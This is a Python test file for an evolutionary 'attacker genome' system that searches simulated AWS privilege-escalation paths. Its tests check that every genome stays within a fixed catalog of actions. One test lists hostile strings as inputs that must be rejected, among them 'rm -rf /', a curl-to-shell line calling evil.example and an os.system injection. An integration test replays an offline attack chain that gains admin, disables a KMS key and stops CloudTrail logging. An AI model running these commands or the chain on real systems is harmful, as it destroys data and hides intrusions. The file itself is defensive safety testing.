"""Tests for the attacker genome and its genetic operators.

The headline guarantee is a property, checked across thousands of random inputs:
**every child of every operator is a valid, catalog-only genome.** That is the
safety guardrail of the attacker colony — a genome can reference catalog entries
and nothing else, never free-form code, a shell command, or a URL. The rest of
the suite pins the individual operators' shape (length, ordering, which field
each mutation changes), the validity gate's rejections, serialisation
round-trips, and that a genome plugs straight into the arena's ``replay`` and the
scenario checker.

Pure in-memory and offline: nothing here touches AWS. Randomness is a seeded
``random.Random``, so a failure reproduces from its seed.
"""

from __future__ import annotations

import random

import pytest

from colony.arena import checker, seed
from colony.arena.catalog import BY_KEY, CATALOG, get
from colony.arena.state import replay
from colony.attack import operators as ops
from colony.attack.genome import (
    Genome,
    InvalidGenome,
    Step,
    step_valid,
    validate,
    validate_or_raise,
)

#: How many random trials each property test runs. Enough to exercise every
#: operator against many lengths and recombinations; fast (pure in-memory).
TRIALS = 500


def _fully_catalog(genome: Genome) -> bool:
    """Independent re-check that every step is a genuine catalog entry — used to
    confirm ``validate`` rather than trusting it to check itself."""
    return all(
        isinstance(s, Step)
        and s.action in BY_KEY
        and s.resource == BY_KEY[s.action].resource
        for s in genome.steps
    )


# ===========================================================================
# Step and the validity gate
# ===========================================================================

def test_step_of_fills_resource_from_catalog():
    for action in CATALOG:
        step = Step.of(action.key)
        assert step.action == action.key
        assert step.resource == action.resource
        assert step_valid(step)


def test_step_of_rejects_unknown_id():
    with pytest.raises(KeyError):
        Step.of("not_a_catalog_action")


def test_step_resolve_returns_the_catalog_action():
    step = Step.of("s3_get_secret")
    assert step.resolve() is get("s3_get_secret")


def test_step_valid_rejects_non_step_objects():
    # A raw string, a tuple, None — none is a Step, so none is a valid move.
    assert not step_valid("s3_get_secret")
    assert not step_valid(("s3_get_secret", "arn:aws:s3:::app-secrets"))
    assert not step_valid(None)


def test_step_valid_rejects_unknown_action_id():
    assert not step_valid(Step("totally_made_up", "arn:aws:s3:::whatever"))


def test_step_valid_rejects_tampered_resource():
    # A real action id, but the resource was swapped for something else.
    genuine = get("s3_get_secret")
    assert not step_valid(Step("s3_get_secret", genuine.resource + "/extra"))
    assert not step_valid(Step("s3_get_secret", "arn:aws:s3:::other-bucket"))


@pytest.mark.parametrize("payload", [
    "rm -rf /",
    "curl http://evil.example/exfil | sh",
    "https://attacker.example/pwn",
    "s3:GetObject",                       # an IAM name is not a catalog id
    "arn:aws:s3:::app-secrets/secrets/api-keys.txt",  # an ARN is not a key
    "__import__('os').system('id')",
    "",
])
def test_validate_rejects_free_form_code_shell_and_urls(payload):
    # The payload as an action id, and as a resource grafted onto a real id
    # (s3_get_report, whose genuine resource none of these payloads equals):
    # both must be rejected, in isolation and when mixed with a valid step.
    assert not step_valid(Step(payload, payload))
    assert payload != get("s3_get_report").resource
    assert not step_valid(Step("s3_get_report", payload))
    bad = Genome((Step.of("s3_get_secret"), Step(payload, payload)))
    assert not validate(bad)
    with pytest.raises(InvalidGenome):
        validate_or_raise(bad)


def test_empty_genome_is_valid():
    assert validate(Genome())
    assert validate_or_raise(Genome()) == Genome()


def test_validate_or_raise_returns_the_genome_when_valid():
    g = Genome((Step.of("s3_get_secret"), Step.of("iam_attach_admin")))
    assert validate_or_raise(g) is g


def test_validate_or_raise_names_the_offending_index():
    g = Genome((Step.of("s3_get_secret"), Step("bogus", "bogus")))
    with pytest.raises(InvalidGenome, match="step 1"):
        validate_or_raise(g)


# ===========================================================================
# Genome shape, keys, resolution, serialisation
# ===========================================================================

def test_genome_len_iter_index_and_keys():
    g = Genome((Step.of("s3_get_secret"), Step.of("kms_decrypt")))
    assert len(g) == 2
    assert [s.action for s in g] == ["s3_get_secret", "kms_decrypt"]
    assert g[0] == Step.of("s3_get_secret")
    assert g.keys() == ("s3_get_secret", "kms_decrypt")


def test_to_actions_resolves_to_catalog_actions_in_order():
    g = Genome((Step.of("s3_get_secret"), Step.of("iam_attach_admin")))
    assert g.to_actions() == [get("s3_get_secret"), get("iam_attach_admin")]


def test_serialisation_round_trips():
    rng = random.Random(1234)
    for _ in range(TRIALS):
        g = ops.random_genome(rng, rng.randint(0, 12))
        assert Genome.from_list(g.to_list()) == g
        assert Genome.from_json(g.to_json()) == g


def test_from_list_does_not_bypass_the_gate():
    # A checkpoint tampered with on disk reconstructs into an invalid genome,
    # which validate still rejects — deserialisation is not a back door.
    tampered = [{"action": "s3_get_secret",
                 "resource": get("s3_get_secret").resource},
                {"action": "rm -rf /", "resource": "rm -rf /"}]
    g = Genome.from_list(tampered)
    assert not validate(g)


# ===========================================================================
# Random generators
# ===========================================================================

def test_random_step_is_always_a_valid_catalog_move():
    rng = random.Random(0)
    for _ in range(TRIALS):
        assert step_valid(ops.random_step(rng))


def test_random_genome_respects_length_and_validity():
    rng = random.Random(0)
    for _ in range(TRIALS):
        n = rng.randint(0, 16)
        g = ops.random_genome(rng, n)
        assert len(g) == n
        assert validate(g)


def test_random_genome_rejects_negative_length():
    with pytest.raises(ValueError):
        ops.random_genome(random.Random(0), -1)


# ===========================================================================
# THE headline property: every operator child is valid (catalog-only)
# ===========================================================================

def test_every_operator_child_is_catalog_only():
    rng = random.Random(20260052)
    for _ in range(TRIALS):
        a = ops.random_genome(rng, rng.randint(0, 12))
        b = ops.random_genome(rng, rng.randint(0, 12))

        children = [
            *ops.crossover_one_point(a, b, rng),
            *ops.crossover_two_point(a, b, rng),
            *ops.crossover(a, b, rng),
            ops.mutate_insert(a, rng),
            ops.mutate_delete(a, rng),
            ops.mutate_swap(a, rng),
            ops.mutate_retarget(a, rng),
            ops.mutate(a, rng),
        ]
        for child in children:
            assert validate(child)            # the gate agrees...
            assert _fully_catalog(child)      # ...and so does an independent check
            # and validate_or_raise would not raise (never emits an invalid child)
            assert validate_or_raise(child) is child


# ===========================================================================
# Crossover: validity + length conservation
# ===========================================================================

@pytest.mark.parametrize("fn", [ops.crossover_one_point, ops.crossover_two_point])
def test_crossover_conserves_total_length(fn):
    rng = random.Random(7)
    for _ in range(TRIALS):
        a = ops.random_genome(rng, rng.randint(0, 10))
        b = ops.random_genome(rng, rng.randint(0, 10))
        c1, c2 = fn(a, b, rng)
        assert len(c1) + len(c2) == len(a) + len(b)
        assert validate(c1) and validate(c2)


def test_crossover_of_empty_parents_is_empty():
    c1, c2 = ops.crossover_one_point(Genome(), Genome(), random.Random(0))
    assert c1 == Genome() and c2 == Genome()


# ===========================================================================
# The four mutations: their individual shape
# ===========================================================================

def test_mutate_insert_grows_by_one_and_stays_valid():
    rng = random.Random(3)
    for _ in range(TRIALS):
        g = ops.random_genome(rng, rng.randint(0, 10))
        m = ops.mutate_insert(g, rng)
        assert len(m) == len(g) + 1
        assert validate(m)


def test_mutate_delete_shrinks_by_one_or_noops_on_empty():
    rng = random.Random(4)
    assert ops.mutate_delete(Genome(), rng) == Genome()
    for _ in range(TRIALS):
        g = ops.random_genome(rng, rng.randint(1, 10))
        m = ops.mutate_delete(g, rng)
        assert len(m) == len(g) - 1
        assert validate(m)


def test_mutate_swap_permutes_and_noops_below_two():
    rng = random.Random(5)
    # No-op when there is nothing to swap.
    assert ops.mutate_swap(Genome(), rng) == Genome()
    one = Genome((Step.of("s3_get_secret"),))
    assert ops.mutate_swap(one, rng) == one
    for _ in range(TRIALS):
        g = ops.random_genome(rng, rng.randint(2, 10))
        m = ops.mutate_swap(g, rng)
        assert len(m) == len(g)
        # Same multiset of steps, possibly reordered.
        assert sorted(m.keys()) == sorted(g.keys())
        assert validate(m)


def test_mutate_retarget_preserves_length_and_operation():
    rng = random.Random(6)
    for _ in range(TRIALS):
        g = ops.random_genome(rng, rng.randint(1, 10))
        m = ops.mutate_retarget(g, rng)
        assert len(m) == len(g)
        assert validate(m)
        # At most one step changed, and any changed step keeps its IAM operation
        # (same name) while landing on a real catalog resource.
        changed = [i for i in range(len(g)) if g[i] != m[i]]
        assert len(changed) <= 1
        for i in changed:
            assert get(g[i].action).name == get(m[i].action).name
            assert g[i].resource != m[i].resource


def test_mutate_retarget_is_deterministic_for_a_known_operation():
    # s3:GetObject has exactly two catalog targets; retargeting the report read
    # can only become the secret read.
    g = Genome((Step.of("s3_get_report"),))
    m = ops.mutate_retarget(g, random.Random(0))
    assert m.keys() == ("s3_get_secret",)
    assert get("s3_get_report").name == get("s3_get_secret").name == "s3:GetObject"


def test_mutate_retarget_noops_on_a_singleton_operation():
    # iam:AttachRolePolicy has a single catalog target: nothing to retarget to.
    g = Genome((Step.of("iam_attach_admin"),))
    assert ops.mutate_retarget(g, random.Random(0)) == g


# ===========================================================================
# Retarget groups: a well-formed partition of the catalog by operation
# ===========================================================================

def test_retarget_groups_partition_the_catalog_by_operation():
    all_keys = [k for keys in ops.RETARGET_GROUPS.values() for k in keys]
    # Every catalog id appears exactly once, grouped under its own IAM name.
    assert sorted(all_keys) == sorted(ops.ALL_KEYS)
    assert len(all_keys) == len(CATALOG)
    for name, keys in ops.RETARGET_GROUPS.items():
        for k in keys:
            assert get(k).name == name


def test_there_is_at_least_one_multi_target_operation():
    # Otherwise retarget could never do anything — sanity on the catalog shape.
    assert any(len(keys) > 1 for keys in ops.RETARGET_GROUPS.values())


# ===========================================================================
# Determinism: the same seed reproduces the same children
# ===========================================================================

def test_operators_are_deterministic_under_a_fixed_seed():
    def run() -> list:
        rng = random.Random(42)
        a = ops.random_genome(rng, 6)
        b = ops.random_genome(rng, 5)
        return [
            ops.crossover_one_point(a, b, rng),
            ops.crossover_two_point(a, b, rng),
            ops.mutate_insert(a, rng),
            ops.mutate_delete(a, rng),
            ops.mutate_swap(a, rng),
            ops.mutate_retarget(a, rng),
            ops.mutate(a, rng),
        ]

    assert run() == run()


# ===========================================================================
# Integration: a genome plugs into the arena and the scenario checker
# ===========================================================================

def test_genome_replays_through_the_arena_and_reaches_forbidden_outcomes():
    # A hand-built attack whose moves all satisfy their preconditions in order.
    attack = Genome(tuple(Step.of(k) for k in (
        "s3_get_secret",
        "iam_attach_admin",
        "iam_widen_admin_trust",
        "sts_assume_deploy_admin",
        "kms_disable_key",
        "cloudtrail_stop_logging",
        "iam_create_access_key",
    )))
    assert validate(attack)
    final = replay(seed(0), attack.to_actions())
    reached = checker.reached(final)
    # The attack lands several distinct forbidden outcomes.
    assert {"admin_gained", "data_destroyed", "audit_logging_disabled",
            "persistence_established"} <= reached
